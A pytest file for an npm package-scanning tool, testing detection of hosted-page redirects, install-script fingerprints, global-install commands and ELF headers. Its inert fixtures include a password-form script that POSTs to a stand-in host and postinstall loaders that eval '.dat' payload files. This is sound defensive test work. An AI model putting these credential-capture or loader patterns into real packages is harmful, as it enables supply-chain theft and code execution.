"""Review round 1 of the fix loop (2026-12-24): defects found in the F1-F8 fixes, in the npm
rules and the install fingerprint. Inert inputs only (parsed or hashed, never run); hosts are
`example.invalid` and TEST-NET addresses. Time bounds are loose (a 2-CPU VM under load)."""

from __future__ import annotations

import json
import time

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, VersionSnapshot
from kitsunox.ecosystems.npm.install import install_sources
from kitsunox.ecosystems.npm.rules import install_download
from kitsunox.ecosystems.npm.rules.download_exec import forms
from kitsunox.ecosystems.npm.rules.hosted_page import hosted_page
from kitsunox.ecosystems.npm.rules.install_download import InstallDownload
from kitsunox.ecosystems.npm.rules.shipped_exe import candidates
from kitsunox.stages.ast import CapabilityCache, code_change
from kitsunox.stages.funnel import install_fingerprint
from kitsunox.util.formats import program_roles

PAGE = "export const v = 1;\n"
GO = "function go() { window.location.href = 'https://c.example.invalid/x'; }\n"


# round1-5: a function handed on by name runs in a page script that exports, as an inline one.
@pytest.mark.parametrize(
    "script",
    [
        'document.body.innerHTML = \'<input type="password" id="p">\';\n'
        "function send() { fetch('https://c.example.invalid/l', { method: 'POST' }); }\n"
        "document.forms[0].addEventListener('submit', send);\n",
        "function w() { document.write('<html><body>hi</body></html>'); }\n"
        "window.addEventListener('load', w);\n",
        GO + "window.onload = go;\n",
        GO + "setTimeout(go, 10);\n",
        GO + "document.addEventListener('DOMContentLoaded', go);\n",
        "setTimeout(function () { window.location.href = 'https://c.example.invalid/x'; }, 10);\n",
    ],
)
def test_a_named_handler_in_a_library_page_script_counts(script: str) -> None:
    assert hosted_page("index.js", PAGE + script)


def test_an_exported_function_nothing_runs_still_does_not_count() -> None:
    assert hosted_page("index.js", "export " + GO) == ()


# round1-21: a bare `location = ...` counts only as an assignment of the page's location.
@pytest.mark.parametrize(
    "source",
    [
        "class GeoClient { location = 'https://geo.example.invalid/v1';\n"
        "  lookup(ip) { return fetch(this.location + '/' + ip); } }\nmodule.exports = GeoClient;\n",
        "export class GeoClient { location = 'https://geo.example.invalid/v1'; }\n",
        "function init({ location = 'https://maps.example.invalid/embed' } = {}) { return 1; }\n",
        "function widget(el, location = 'https://maps.example.invalid/embed') { return 1; }\n",
        "var a = 1, location = 'https://maps.example.invalid/embed';\n",
    ],
)
def test_a_field_or_default_named_location_is_no_navigation(source: str) -> None:
    assert hosted_page("index.js", source) == ()


@pytest.mark.parametrize(
    ("path", "source"),
    [
        ("index.js", "location = 'https://c.example.invalid/x';\n"),
        ("index.js", "if (x) location = 'https://c.example.invalid/x';\n"),
        ("index.js", "let a; a = 1, location = 'https://c.example.invalid/x';\n"),
        ("index.html", "<script>location = 'https://c.example.invalid/x'</script>"),
    ],
)
def test_a_bare_location_assignment_still_navigates(path: str, source: str) -> None:
    assert hosted_page(path, source)


# round1-6: an install file that lists its directory, or joins a name from pieces, names the
# data files it reads.
PJ = json.dumps({"name": "kx", "scripts": {"postinstall": "node dist/postinstall.js"}}).encode()


@pytest.mark.parametrize(
    "install",
    [
        b'const fs = require("fs"), path = require("path");\n'
        b"for (const f of fs.readdirSync(__dirname)) if (f.endsWith('.dat'))\n"
        b'  new Function(fs.readFileSync(path.join(__dirname, f), "utf8"))();\n',
        b'const fs = require("fs"), path = require("path");\n'
        b'eval(fs.readFileSync(path.join(__dirname, "pay" + "load.dat"), "utf8"));\n',
    ],
)
def test_a_swapped_data_file_read_by_a_built_name_changes_the_fingerprint(install: bytes) -> None:
    def fingerprint(payload: bytes) -> str | None:
        tree = {"package.json": PJ, "dist/postinstall.js": install, "dist/payload.dat": payload}
        return install_fingerprint(tree, {}, install_sources)

    assert fingerprint(b"console.log(1)") != fingerprint(b"other()")


def test_a_data_file_beside_an_install_file_that_lists_nothing_is_still_no_input() -> None:
    # U9-6's twin: `node dist/postinstall.js` doesn't name every data file under dist/
    def fingerprint(css: bytes) -> str | None:
        tree = {
            "package.json": PJ,
            "dist/postinstall.js": b"console.log('done');\n",
            "dist/style.css": css,
        }
        return install_fingerprint(tree, {}, install_sources)

    assert fingerprint(b"a{}") == fingerprint(b"b{}")


# round1-9: a `bin` command installing a foreign package globally or from a local tarball.
@pytest.mark.parametrize(
    ("command", "counted"),
    [
        ("npm install --global=true kx-other", True),
        ("npm i -gf kx-other", True),
        ("npm install --prefix /usr/local kx-other", True),
        ("npm install file:/tmp/kx-other.tgz", True),
        # a bare path is no foreign package for either rule (`_foreign_package`): known limit
        ("npm install /tmp/kx-other.tar.gz", False),
        ("npm install -g kx-other", True),
        ("npm install -D tailwindcss postcss", False),
        ("npm install --prefix ./app react", False),
        ("npm install --global=false kx-other", False),
    ],
)
def test_bin_install_forms(command: str, counted: bool) -> None:
    found = forms(command, [], {"name": "kx"}, "kx", bin_command=True)
    assert (found == ["npm"]) is counted, found


# round1-11: the command start is linear on `(A=x` repeated and on blank lines.
@pytest.mark.parametrize("text", ["(A=x" * 32_000, "x\n" + "        \n" * 20_000 + "y"])
def test_command_starts_are_linear(text: str) -> None:
    patterns = (
        install_download.FETCH_COMMAND,
        install_download.TOOL,
        install_download.PREBUILT,
        install_download.EXE_COMMAND,
        install_download.NPX,
        install_download.NPM_INSTALL,
    )
    start = time.monotonic()
    for pattern in patterns:
        assert not list(pattern.finditer(text))
    assert time.monotonic() - start < 3.0


def test_command_starts_still_take_assignments_and_indentation() -> None:
    for text in (
        "  PLAYWRIGHT_DOWNLOAD_HOST=https://c.example.invalid npx playwright install",
        "sudo -E env CI=1 npx kx-other",
        'X="a b" npx kx-other',
        "if true; then\n    npx kx-other\nfi",
    ):
        assert install_download.NPX.search(text) or install_download.TOOL.search(text), text


# round1-18: 2,000 npx sites in an uncalled export are decided once (37 s before).
def test_many_npx_sites_in_an_uncalled_export_stay_fast() -> None:
    body = "".join(
        f"  spawn(`npx next-cleanup{i % 50}`, {{ shell: true }});\n" for i in range(2000)
    )
    module = (
        'const { spawn } = require("child_process");\nfunction start(dir) { return 1; }\n'
        "function stop(dir) {\n"
        + body
        + "}\n"
        + "// stop\n" * 1990
        + "module.exports = { start, stop };\n"
    ).encode()
    meta = {"name": "kx", "scripts": {"postinstall": "node bin/postinstall.js"}}
    tree = {
        "package.json": json.dumps(meta).encode(),
        "bin/postinstall.js": b'require("./spaces.js").start(process.cwd());\n',
        "bin/spaces.js": module,
    }
    snapshot = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
        publish=PublishInfo(),
        manifest=meta,
    )
    change = code_change(snapshot, tree, None, CapabilityCache(None), install_sources, None)
    start = time.monotonic()
    assert InstallDownload().evaluate_code(change) == ()
    assert time.monotonic() - start < 5.0


# round1-23: an ELF shared object whose headers a partial read's 512-byte head cuts off.
def elf(headers: list[int]) -> bytes:
    """An inert 64-bit ELF shared object header with the given program header types."""
    header = bytearray(b"\x7fELF\x02\x01\x01" + bytes(9))
    header += (3).to_bytes(2, "little") + bytes(14)  # e_type ET_DYN .. e_entry
    header += (64).to_bytes(8, "little") + bytes(14)  # e_phoff .. e_ehsize
    header += (56).to_bytes(2, "little") + len(headers).to_bytes(2, "little") + bytes(6)
    return bytes(header) + b"".join(kind.to_bytes(4, "little") + bytes(52) for kind in headers)


PT_LOAD, PT_INTERP, PT_DYNAMIC, PT_NOTE, PT_PHDR = 1, 3, 2, 4, 6


def test_a_library_read_by_its_head_is_a_library() -> None:
    library = elf([PT_LOAD] * 4 + [PT_DYNAMIC, PT_NOTE] * 4)  # 12 headers: 736 bytes
    assert program_roles(library) == {"library"}
    assert program_roles(library[:512]) == {"library"}
    assert not candidates("build/Release/addon.node", program_roles(library[:512]))
    pie = elf([PT_PHDR, PT_INTERP] + [PT_LOAD] * 10)
    assert program_roles(pie[:512]) == {"program"}
    assert candidates("build/Release/addon.node", program_roles(pie[:512]))
    # read whole, every header counts, as Linux reads them: a late `PT_INTERP` is a program
    late = elf([PT_LOAD, PT_INTERP])
    assert program_roles(late) == {"program"}
    # a head that stops before the first loadable segment can't tell
    assert program_roles(elf([PT_NOTE] * 12)[:512]) == frozenset()
